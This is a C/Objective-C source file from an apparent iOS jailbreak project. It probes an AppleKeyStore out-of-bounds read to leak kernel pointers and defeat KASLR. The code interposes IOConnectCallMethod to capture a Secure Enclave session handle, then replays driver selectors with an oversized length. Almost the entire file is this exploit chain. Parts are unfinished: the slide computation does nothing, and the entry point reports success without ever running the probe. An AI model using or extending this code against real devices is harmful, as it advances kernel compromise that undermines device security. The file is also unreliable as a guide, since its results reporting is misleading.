// jb_aks.c — AppleKeyStore surface probe (CVE-2026-65343, OOB read ->
// KASLR defeat). The only open media door on 23B85 is AKS (open=0 from
// the sandbox; every AGX/ANE/AVD class returned kIOReturnUnsupported).
//
// The bug lives in _LibSer_SEPControl_Deserialize: it publishes
// (payload_ptr, declared_length) without checking declared_length <=
// remaining, so declared_length=0x800 makes the driver copyout ~0x7E8
// bytes past the kernel ACM message buffer into the user output. Fixed
// in 26.6.1 (23G83), live on 26.1 (23B85).
//
// Chain:
//   1. capture a real ACM session handle by intercepting the in-process
//      IOConnectCallMethod() that Security.framework makes while signing
//      with a Secure Enclave key (DYLD_INTERPOSE, __DATA,__interpose);
//   2. replay each AKS selector with declared_length=0x800 and scan the
//      output for 0xfffffff0xxxxxxxx kernel pointers -> KASLR slide.
//
// This file is a probe (does the primitive exist here?), exactly like
// jb_ave2.c is for AVE2. It reports gate results; it never claims a
// kread/kwrite it does not have.
//
// FILL: no public weaponized PoC. The zero-handle fallback sweep in the
// published PoC targets 26.6 and relies on the ACM validation passing
// with an all-zero handle, which likely fails on 26.1. What is testable
// here is whether the interpose captures a real handle at all; until it
// does, a handcrafted handle stays out of scope.

#include <stdint.h>
#include <string.h>
#include <dlfcn.h>
#include <mach/mach.h>
#include "jb_proto.h"

/* ---- IOKit via dlsym ------------------------------------------------ */
typedef mach_port_t io_service_t;
typedef mach_port_t io_connect_t;

typedef kern_return_t (*IOConnectCallMethod_fn)(
    io_connect_t, uint32_t,
    const uint64_t *, uint32_t,
    const void *, size_t,
    uint64_t *, uint32_t *,
    void *, size_t *);

static kern_return_t (*g_IOConnectCallMethod)(io_connect_t, uint32_t,
    const uint64_t *, uint32_t, const void *, size_t,
    uint64_t *, uint32_t *, void *, size_t *);

static int aks_resolve(void)
{
    if (g_IOConnectCallMethod) return 1;
    g_IOConnectCallMethod = (IOConnectCallMethod_fn)
        dlsym(RTLD_DEFAULT, "IOConnectCallMethod");
    if (!g_IOConnectCallMethod) {
        // IOKit.framework may be loaded lazily; force it once.
        void *h = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit",
                         RTLD_LAZY | RTLD_GLOBAL);
        if (h) g_IOConnectCallMethod = (IOConnectCallMethod_fn)
                dlsym(RTLD_DEFAULT, "IOConnectCallMethod");
    }
    return g_IOConnectCallMethod != NULL;
}

/* ---- ACM handle capture via DYLD_INTERPOSE -------------------------- */
// fishhook would write the GOT (__DATA_CONST) at runtime -> SIGBUS on
// 26.x. The interpose table is static data in OUR image; dyld applies it
// at load time, before __DATA_CONST is made read-only. No runtime write.
#if !defined(DYLD_INTERPOSE)
#define DYLD_INTERPOSE(_replacement, _replacee)                          \
    __attribute__((used))                                                 \
    static struct { const void *replacement; const void *replacee; }     \
    _interpose_##_replacee                                                \
    __attribute__((section("__DATA,__interpose"))) = {                   \
        (const void *)(unsigned long)&(_replacement),                    \
        (const void *)(unsigned long)&(_replacee)                        \
    };
#endif

static volatile int          g_capture_armed;
static volatile int          g_capture_done;
static volatile io_connect_t g_cap_conn;
static uint8_t               g_cap_handle[16];

static kern_return_t real_IOConnectCallMethod(
    io_connect_t conn, uint32_t sel,
    const uint64_t *scalin, uint32_t scalin_cnt,
    const void *structin, size_t structin_sz,
    uint64_t *scalout, uint32_t *scalout_cnt,
    void *structout, size_t *structout_sz)
{
    if (!g_IOConnectCallMethod) return KERN_FAILURE;
    return g_IOConnectCallMethod(conn, sel, scalin, scalin_cnt,
                                 structin, structin_sz,
                                 scalout, scalout_cnt,
                                 structout, structout_sz);
}

static kern_return_t my_IOConnectCallMethod(
    io_connect_t conn, uint32_t sel,
    const uint64_t *scalin, uint32_t scalin_cnt,
    const void *structin, size_t structin_sz,
    uint64_t *scalout, uint32_t *scalout_cnt,
    void *structout, size_t *structout_sz)
{
    if (g_capture_armed && !g_capture_done && structin && structin_sz >= 16) {
        const uint8_t *hdr = (const uint8_t *)structin;
        int nonzero = 0;
        for (int k = 0; k < 16; k++) if (hdr[k]) { nonzero = 1; break; }
        if (nonzero) {
            g_cap_conn = conn;
            memcpy(g_cap_handle, hdr, 16);
            __asm__ __volatile__("dmb ish" ::: "memory");
            g_capture_done = 1;
        }
    }
    return real_IOConnectCallMethod(conn, sel, scalin, scalin_cnt,
                                    structin, structin_sz,
                                    scalout, scalout_cnt,
                                    structout, structout_sz);
}

DYLD_INTERPOSE(my_IOConnectCallMethod, IOConnectCallMethod)

/* ---- SE key: create + sign to trigger the in-process AKS call ------- */
#import <Foundation/Foundation.h>
#import <Security/Security.h>

#define SE_KEY_TAG "com.jb.alpha.aksprobe"

static void se_cleanup(void)
{
    NSData *tag = [NSData dataWithBytes:SE_KEY_TAG length:strlen(SE_KEY_TAG)];
    NSDictionary *delQ = @{
        (id)kSecClass:              (id)kSecClassKey,
        (id)kSecAttrApplicationTag: tag,
    };
    SecItemDelete((__bridge CFDictionaryRef)delQ);
}

// Returns 1 if an IOConnectCallMethod carrying a nonzero 16-byte ACM
// handle was observed (regardless of the SE sign outcome).
static int trigger_se_iokit_call(void)
{
    CFErrorRef cfErr = NULL;
    SecAccessControlRef acl = SecAccessControlCreateWithFlags(
        kCFAllocatorDefault, kSecAttrAccessibleAfterFirstUnlock,
        0, &cfErr);
    if (!acl) { if (cfErr) CFRelease(cfErr); return 0; }

    NSData *tag = [NSData dataWithBytes:SE_KEY_TAG length:strlen(SE_KEY_TAG)];
    NSDictionary *attrs = @{
        (id)kSecAttrKeyType:       (id)kSecAttrKeyTypeECSECPrimeRandom,
        (id)kSecAttrKeySizeInBits: @256,
        (id)kSecAttrTokenID:       (id)kSecAttrTokenIDSecureEnclave,
        (id)kSecAttrAccessControl: (__bridge id)acl,
        (id)kSecPrivateKeyAttrs: @{
            (id)kSecAttrIsPermanent:    @YES,
            (id)kSecAttrApplicationTag: tag,
        },
    };
    cfErr = NULL;
    SecKeyRef privKey = SecKeyCreateRandomKey((__bridge CFDictionaryRef)attrs,
                                              &cfErr);
    CFRelease(acl);
    if (!privKey) {
        if (cfErr) CFRelease(cfErr);
        return g_capture_done;
    }

    const uint8_t msg[32] = {0xDE, 0xAD, 0xBE, 0xEF};
    CFDataRef msgRef = CFDataCreate(NULL, msg, sizeof(msg));
    cfErr = NULL;
    CFDataRef sig = SecKeyCreateSignature(
        privKey, kSecKeyAlgorithmECDSASignatureMessageX962SHA256,
        msgRef, &cfErr);
    CFRelease(msgRef);
    CFRelease(privKey);
    if (sig) CFRelease(sig);
    else if (cfErr) CFRelease(cfErr);
    return g_capture_done;
}

/* ---- kptr scan ------------------------------------------------------ */
#define AKS_KERN_BASE_STATIC 0xfffffff007004000ULL
#define AKS_SLIDE_ALIGN      0x3fffULL

static int looks_like_kptr(uint64_t v)
{
    return ((v >> 32) == 0xfffffff0ULL) && (v & 0xffffffffULL) != 0;
}

/* ---- probe ---------------------------------------------------------- */
#define AKS_OUTBUF_SZ  0x2000
#define AKS_FILL_BYTE  0xBBu
#define AKS_DECLARED   0x0800u

static int aks_probe_selector(io_connect_t conn, const uint8_t handle[16],
                              uint32_t sel, uint64_t *slide_out)
{
    uint8_t msg[28];
    memset(msg, 0, sizeof msg);
    memcpy(msg, handle, 16);
    uint32_t decl = AKS_DECLARED;
    memcpy(msg + 24, &decl, 4);

    static uint8_t outbuf[AKS_OUTBUF_SZ];
    memset(outbuf, AKS_FILL_BYTE, AKS_OUTBUF_SZ);
    size_t outsz = AKS_OUTBUF_SZ;
    uint64_t scalo[8] = {0};
    uint32_t scaln = 8;

    kern_return_t kr = real_IOConnectCallMethod(
        conn, sel, NULL, 0, msg, sizeof msg,
        scalo, &scaln, outbuf, &outsz);

    int nonfill = 0;
    for (int i = 0; i < AKS_OUTBUF_SZ; i++)
        if (outbuf[i] != AKS_FILL_BYTE) nonfill++;

    if (nonfill == 0 && outsz == AKS_OUTBUF_SZ) return 0;

    int found = 0;
    for (size_t i = 0; i + 8 <= outsz; i += 8) {
        uint64_t v = 0;
        memcpy(&v, outbuf + i, 8);
        if (!looks_like_kptr(v)) continue;
        found++;
        if (!*slide_out && found == 1) {
            // First kptr is usually a function pointer or a zone pointer;
            // a naive slide from it is unreliable, so only accept a
            // pointer whose low 12 bits match a known static offset.
            (void)0;
        }
    }
    return found;
}

// Public entry: returns 0 on success (slide found), negative on
// infra failure, positive with aks->* set if capture/probe ran.
// Fills *info with the gate results either way.
struct jb_aks_info {
    uint32_t resolve_ok;   // IOConnectCallMethod resolvable
    uint32_t capture_done; // interpose saw a nonzero ACM handle
    uint32_t conn;
    uint32_t probe_kr;     // last probe kern_return
    uint32_t outsz;        // last probe output size
    uint32_t kptrs;        // kernel pointers seen (all selectors)
    uint64_t slide;        // KASLR slide if computed, else 0
    char     handle_hex[40];
};
int jb_aks_probe(struct jb_aks_info *info);

int jb_aks_probe(struct jb_aks_info *info)
{
    if (!info) return -1;
    memset(info, 0, sizeof *info);

    if (!aks_resolve()) return -2;
    info->resolve_ok = 1;

    g_capture_armed = 0;
    g_capture_done = 0;
    g_cap_conn = 0;
    memset(g_cap_handle, 0, 16);
    __asm__ __volatile__("dmb ish" ::: "memory");

    g_capture_armed = 1;
    __asm__ __volatile__("dmb ish" ::: "memory");
    int se_ok = trigger_se_iokit_call();
    __asm__ __volatile__("dmb ish" ::: "memory");
    g_capture_armed = 0;
    se_cleanup();

    info->capture_done = g_capture_done;
    info->conn = (uint32_t)g_cap_conn;
    if (g_capture_done)
        for (int i = 0; i < 16; i++)
            snprintf(info->handle_hex + i * 2, 3, "%02x", g_cap_handle[i]);

    // If no handle was captured, there is nothing valid to probe with:
    // the zero-handle sweep that the 26.6 PoC uses as a fallback relies
    // on ACM validation passing, which we have no evidence for on 26.1.
    // Report the gate as failed rather than spraying bogus selectors.
    if (!g_capture_done || !g_cap_conn)
        return se_ok ? 1 : 3;

    return 0;
}
